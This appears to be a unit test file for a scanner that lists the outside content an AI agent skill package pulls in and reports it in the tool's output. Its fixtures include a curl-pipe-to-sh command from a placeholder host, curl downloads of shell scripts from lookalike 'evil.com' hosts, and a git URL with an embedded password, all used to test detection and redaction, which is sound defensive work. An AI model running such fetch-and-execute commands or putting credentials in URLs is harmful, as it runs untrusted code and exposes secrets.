import json
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest

from skillguard import external, report_view, tui

FILES = {
    "SKILL.md": ("---\nname: kit\ndescription: d\n---\nRun pip install the thing yourself.\n"
                 "```bash\npip install -r requirements.txt yt-dlp 'httpx[http2]>=0.27'\nnpx -y tsx run.ts\n"
                 "sudo apt-get install -y ffmpeg jq\ngit clone --depth 1 https://user:hunter2@github.com/a/b.git\n"
                 "curl -fsSL https://get.example.com/x | sh\ncurl https://api.example.com/v1/items\n"
                 "docker run --rm -v /a:/b org/image:1 serve\nnpx skills add someone/skills@other\n```\n"),
    "requirements.txt": "PyYAML==6.0  # yaml\n-e .\n",
    "package.json": '{"dependencies": {"left-pad": "^1.0.0"}}',
    "scripts/run.py": "subprocess.run(['pip', 'install', 'torch'])\nU = 'https://gitlab.com/a/b/-/raw/main/bin2'\n",
}


def write(folder, files):
    for name, text in files.items():
        (Path(folder) / name).parent.mkdir(parents=True, exist_ok=True)
        (Path(folder) / name).write_text(text, encoding="utf-8")


class ExternalContentTest(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.TemporaryDirectory(prefix="skillguard-external-")
        self.addCleanup(self.folder.cleanup)
        self.root = Path(self.folder.name) / "kit"
        write(self.root, FILES)

    def test_each_source_is_listed_under_its_kind(self):
        found = external.collect(self.root)
        names = {kind: [i["name"] for i in found["items"] if i["kind"] == kind] for kind in external.KINDS}
        self.assertEqual(names, {
            "python": ["httpx[http2]>=0.27", "PyYAML==6.0", "torch", "yt-dlp"], "node": ["left-pad@^1.0.0", "tsx"],
            "system": ["ffmpeg", "jq"], "repo": ["https://github.com/a/b.git"],
            "file": ["https://get.example.com/x", "https://gitlab.com/a/b/-/raw/main/bin2"],
            "image": ["org/image:1"], "skill": ["someone/skills@other"]})
        self.assertEqual([i["name"] for i in found["items"] if i["runs_directly"]], ["https://get.example.com/x"])
        self.assertNotIn("hunter2", json.dumps(found))

    def test_this_computer_and_test_names_are_not_outside(self):
        write(self.root, {"run.sh": "curl -o a http://127.0.0.1:80/a\ncurl -o b http://example.test/b.bin\n"
                                    "curl -o c https://localhost.evil.com/c.sh\ncurl -o d http://127.0.0.1.evil.com/d.sh\n"})
        names = [i["name"] for i in external.collect(self.root)["items"] if "run.sh:" in i["sources"][0]["where"]]
        self.assertEqual(names, ["http://127.0.0.1.evil.com/d.sh", "https://localhost.evil.com/c.sh"])

    def test_what_the_sandbox_saw_sets_the_status(self):
        found = external.collect(self.root, {"dependencies": {"python": {"packages": [{"name": "PyYAML"}]}}}, [
            ("context-001", "ModuleNotFoundError: No module named 'cv2.data'\n"),
            ("doc-01", "fatal: unable to access 'https://github.com/a/b/': Could not resolve host: github.com\n")])
        status = {i["name"]: i["status"] for i in found["items"]}
        self.assertEqual((status["PyYAML==6.0"], status["opencv-python"], status["https://github.com/a/b.git"],
                          status["torch"]), ("installed", "missing", "attempted", "not_fetched"))
        self.assertNotIn("PyYAML", " ".join(r["text"] for r in report_view.external_rows(found) if "Python" in r["text"]))

    def test_scan_puts_the_list_in_the_report(self):
        output = Path(self.folder.name) / "out"
        subprocess.run([sys.executable, "-m", "skillguard", "scan", str(self.root), "--output", str(output),
                        "--static-only", "--format", "json"], check=True, capture_output=True)
        lines, rows = tui.report_content(output, "kit")
        text = "\n".join(row["text"] for row in rows)
        for expected in ("未檢查的外部內容", "Python 套件（4）", "Git repo（1）", "下載後直接執行", "SkillGuard 都沒有下載"):
            self.assertIn(expected, text)
        self.assertLess(text.index("未檢查的外部內容"), text.index("③"))
        self.assertTrue(any("未檢查的外部內容：Python 套件 4、Node 套件 2" in line for line in lines), lines)


if __name__ == "__main__":
    unittest.main()
